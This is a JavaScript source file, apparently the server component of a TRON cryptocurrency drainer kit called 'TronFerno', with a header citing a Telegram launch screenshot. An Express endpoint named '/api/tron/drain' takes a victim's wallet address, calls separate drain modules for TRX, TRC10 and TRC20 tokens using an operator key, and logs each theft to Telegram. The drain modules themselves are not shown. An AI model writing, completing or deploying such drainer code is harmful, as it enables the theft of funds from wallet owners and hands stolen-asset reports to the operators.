/**
 * TRONFERNO — Dedicated TRON blockchain drainer module
 * CONFIRMED — Telegram screenshot #4 ("TronFerno Beta Launch").
 * Supported wallets: TronLink, Trust Wallet, ByBit, Binance Web3, Bitget, TokenPocket
 * Dependency: tronweb (^5.x)
 */
const express = require("express");
const TronWeb = require("tronweb");
const { logToTelegram } = require("./telegram-logger");

const app = express();
app.use(express.json());

const tronWeb = new TronWeb({
  fullHost: process.env.TRON_FULL_HOST || "https://api.trongrid.io",
  privateKey: process.env.TRON_OPERATOR_KEY
});

app.post("/api/tron/drain", async (req, res) => {
  try {
    const { victim_address, token_type, contract_address } = req.body;

    let result;
    switch (token_type) {
      case "trx":
        result = await require("./drain/trx-drain").drain(tronWeb, victim_address);
        break;
      case "trc10":
        result = await require("./drain/trc10-drain").drain(tronWeb, victim_address, contract_address);
        break;
      case "trc20":
        result = await require("./drain/trc20-drain").drain(tronWeb, victim_address, contract_address);
        break;
      default:
        return res.status(400).json({ error: "Invalid token_type" });
    }

    await logToTelegram(`TRON DRAIN: ${token_type} from ${victim_address}`);
    res.json({ status: "ok", result });
  } catch (err) {
    console.error("[tron-ferno]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

const PORT = process.env.TRON_PORT || 3001;
app.listen(PORT, () => {
  console.log(`[TronFerno] :${PORT}`);
});
